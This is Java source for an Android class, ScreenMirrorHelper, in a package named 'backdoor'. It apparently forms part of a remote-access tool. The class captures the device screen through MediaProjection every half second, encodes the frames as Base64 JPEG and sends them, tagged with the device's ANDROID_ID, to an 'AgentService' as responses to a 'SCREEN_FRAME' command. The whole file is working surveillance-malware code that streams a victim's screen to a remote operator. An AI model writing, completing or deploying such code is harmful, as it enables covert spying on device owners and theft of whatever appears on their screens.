package com.lazyframework.backdoor;

import android.content.Context;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.Looper;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.util.Log;
import android.view.WindowManager;

import androidx.annotation.RequiresApi;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;
import java.util.concurrent.atomic.AtomicBoolean;

@RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
public class ScreenMirrorHelper {

    private static final String TAG = "ScreenMirrorHelper";
    private static final int QUALITY = 65;
    private static final long MIN_INTERVAL = 500; // 500ms between frames
    private static final int MAX_RETRY = 3;

    private Context context;
    private MediaProjection mediaProjection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private Handler handler;
    private HandlerThread backgroundThread;
    private Handler backgroundHandler;

    private AtomicBoolean isCapturing = new AtomicBoolean(false);
    private AtomicBoolean isPaused = new AtomicBoolean(false);
    private long lastCaptureTime = 0;
    private int frameCount = 0;
    private int errorCount = 0;

    private static AgentService agentService;

    private int screenWidth, screenHeight, screenDensity;
    private boolean isInitialized = false;

    // ==================== INITIALIZATION ====================

    public void onCreate(Context ctx) {
        this.context = ctx;

        // Create background thread for image processing
        backgroundThread = new HandlerThread("ScreenMirrorThread");
        backgroundThread.start();
        backgroundHandler = new Handler(backgroundThread.getLooper());

        handler = new Handler(Looper.getMainLooper());
        getScreenDimensions();
        isInitialized = true;

        Log.d(TAG, "✅ ScreenMirrorHelper initialized");
    }

    private void getScreenDimensions() {
        try {
            WindowManager wm = (WindowManager) context.getSystemService(Context.WINDOW_SERVICE);
            if (wm == null) {
                setDefaultDimensions();
                return;
            }

            DisplayMetrics metrics = new DisplayMetrics();
            wm.getDefaultDisplay().getMetrics(metrics);

            screenWidth = metrics.widthPixels;
            screenHeight = metrics.heightPixels;
            screenDensity = metrics.densityDpi;

            Log.d(TAG, "📱 Screen: " + screenWidth + "x" + screenHeight + " @ " + screenDensity + "dpi");
        } catch (Exception e) {
            Log.e(TAG, "Error getting screen dimensions: " + e.getMessage());
            setDefaultDimensions();
        }
    }

    private void setDefaultDimensions() {
        screenWidth = 1080;
        screenHeight = 1920;
        screenDensity = 420;
        Log.d(TAG, "Using default dimensions: 1080x1920");
    }

    // ==================== START SCREEN CAPTURE ====================

    public synchronized void startScreenCapture(MediaProjection projection) {
        if (isCapturing.get()) {
            Log.d(TAG, "Already capturing, ignoring start request");
            return;
        }

        if (!isInitialized) {
            Log.e(TAG, "❌ Helper not initialized");
            return;
        }

        if (projection == null) {
            Log.e(TAG, "❌ MediaProjection is null");
            return;
        }

        try {
            this.mediaProjection = projection;

            // Create ImageReader
            imageReader = ImageReader.newInstance(
                    screenWidth,
                    screenHeight,
                    PixelFormat.RGBA_8888,
                    2 // Max images
            );

            // Create VirtualDisplay
            virtualDisplay = projection.createVirtualDisplay(
                    "LazyMirror",
                    screenWidth,
                    screenHeight,
                    screenDensity,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(),
                    null,
                    backgroundHandler
            );

            if (virtualDisplay == null) {
                Log.e(TAG, "❌ VirtualDisplay creation failed");
                cleanup();
                return;
            }

            // Set image listener
            imageReader.setOnImageAvailableListener(
                    this::processImage,
                    backgroundHandler
            );

            isCapturing.set(true);
            isPaused.set(false);
            frameCount = 0;
            errorCount = 0;

            Log.d(TAG, "✅ Screen capture STARTED successfully");

            // Notify AgentService
            if (agentService != null) {
                agentService.onMirrorStarted();
            }

        } catch (Exception e) {
            Log.e(TAG, "❌ Start capture failed: " + e.getMessage(), e);
            cleanup();
        }
    }

    // ==================== PROCESS IMAGE ====================

    private void processImage(ImageReader reader) {
        if (!isCapturing.get() || isPaused.get()) {
            return;
        }

        Image image = null;
        try {
            long now = System.currentTimeMillis();
            if (now - lastCaptureTime < MIN_INTERVAL) {
                return;
            }
            lastCaptureTime = now;

            image = reader.acquireLatestImage();
            if (image == null) {
                // No new image available
                return;
            }

            // Convert Image to Bitmap
            Bitmap bitmap = imageToBitmap(image);
            if (bitmap == null) {
                errorCount++;
                if (errorCount > MAX_RETRY) {
                    Log.w(TAG, "⚠️ Too many errors, resetting...");
                    resetCapture();
                }
                return;
            }

            // Compress to JPEG
            byte[] jpegData = bitmapToJpeg(bitmap);
            bitmap.recycle();

            if (jpegData == null || jpegData.length < 1000) {
                Log.w(TAG, "⚠️ JPEG data too small, skipping");
                return;
            }

            // Send to AgentService
            sendFrameToAgent(jpegData);

            frameCount++;
            if (frameCount % 50 == 0) {
                Log.d(TAG, "📊 Frames captured: " + frameCount);
            }

        } catch (Exception e) {
            Log.e(TAG, "❌ Process image error: " + e.getMessage());
            errorCount++;
        } finally {
            if (image != null) {
                try { image.close(); } catch (Exception e) {}
            }
        }
    }

    // ==================== CONVERT IMAGE TO BITMAP ====================

    private Bitmap imageToBitmap(Image image) {
        try {
            Image.Plane[] planes = image.getPlanes();
            if (planes == null || planes.length == 0) {
                return null;
            }

            ByteBuffer buffer = planes[0].getBuffer();
            if (buffer == null) {
                return null;
            }

            int width = image.getWidth();
            int height = image.getHeight();

            // Create bitmap and copy pixels
            Bitmap bitmap = Bitmap.createBitmap(width, height, Bitmap.Config.ARGB_8888);

            // Copy buffer to bitmap
            int pixelStride = planes[0].getPixelStride();
            int rowStride = planes[0].getRowStride();
            int rowPadding = rowStride - pixelStride * width;

            if (rowPadding == 0) {
                bitmap.copyPixelsFromBuffer(buffer);
            } else {
                // Handle row padding
                ByteBuffer dstBuffer = ByteBuffer.allocate(width * height * 4);
                for (int row = 0; row < height; row++) {
                    buffer.position(row * rowStride);
                    byte[] rowData = new byte[width * 4];
                    buffer.get(rowData);
                    dstBuffer.put(rowData);
                }
                dstBuffer.rewind();
                bitmap.copyPixelsFromBuffer(dstBuffer);
            }

            return bitmap;

        } catch (Exception e) {
            Log.e(TAG, "Image to bitmap error: " + e.getMessage());
            return null;
        }
    }

    private byte[] bitmapToJpeg(Bitmap bitmap) {
        try {
            ByteArrayOutputStream baos = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, QUALITY, baos);
            byte[] data = baos.toByteArray();
            baos.close();
            return data;
        } catch (Exception e) {
            Log.e(TAG, "Bitmap to JPEG error: " + e.getMessage());
            return null;
        }
    }

    // ==================== SEND FRAME TO AGENT ====================

    private void sendFrameToAgent(byte[] jpegData) {
        if (jpegData == null || jpegData.length == 0) {
            return;
        }

        try {
            // Encode to Base64
            String base64 = Base64.encodeToString(jpegData, Base64.NO_WRAP);

            // Create JSON message
            JSONObject json = new JSONObject();
            json.put("type", "response");
            json.put("agent_id", getAgentId());
            json.put("command", "SCREEN_FRAME");

            JSONObject result = new JSONObject();
            result.put("type", "screen_frame");
            result.put("width", screenWidth);
            result.put("height", screenHeight);
            result.put("data", base64);
            result.put("timestamp", System.currentTimeMillis());
            result.put("frame_number", frameCount);

            json.put("result", result);

            // Send via AgentService
            if (agentService != null) {
                agentService.sendScreenFrame(json.toString());
            } else {
                Log.w(TAG, "⚠️ AgentService is null, cannot send frame");
            }

        } catch (Exception e) {
            Log.e(TAG, "❌ Send frame error: " + e.getMessage());
        }
    }

    private String getAgentId() {
        if (context == null) return "unknown";
        return android.provider.Settings.Secure.getString(
                context.getContentResolver(),
                android.provider.Settings.Secure.ANDROID_ID
        );
    }

    // ==================== CONTROL METHODS ====================

    public void pauseCapture() {
        isPaused.set(true);
        Log.d(TAG, "⏸️ Capture paused");
    }

    public void resumeCapture() {
        isPaused.set(false);
        Log.d(TAG, "▶️ Capture resumed");
    }

    public void stopScreenCapture() {
        Log.d(TAG, "⏹️ Stopping screen capture...");
        isCapturing.set(false);
        isPaused.set(false);
        cleanup();

        if (agentService != null) {
            agentService.onMirrorStopped();
        }
    }

    private void resetCapture() {
        Log.d(TAG, "🔄 Resetting capture...");
        cleanup();
        errorCount = 0;
        // Note: Need to restart with new MediaProjection
        // This requires user permission again
    }

    private void cleanup() {
        try {
            if (virtualDisplay != null) {
                virtualDisplay.release();
                virtualDisplay = null;
            }
            if (imageReader != null) {
                imageReader.close();
                imageReader = null;
            }
        } catch (Exception e) {
            Log.e(TAG, "Cleanup error: " + e.getMessage());
        }
    }

    // ==================== GETTERS ====================

    public boolean isCapturing() {
        return isCapturing.get();
    }

    public boolean isPaused() {
        return isPaused.get();
    }

    public int getFrameCount() {
        return frameCount;
    }

    public static void setAgentService(AgentService service) {
        agentService = service;
        Log.d(TAG, "AgentService set: " + (service != null ? "yes" : "no"));
    }

    // ==================== CLEANUP ====================

    public void destroy() {
        stopScreenCapture();
        if (backgroundThread != null) {
            try {
                backgroundThread.quitSafely();
            } catch (Exception e) {}
        }
        Log.d(TAG, "ScreenMirrorHelper destroyed");
    }
}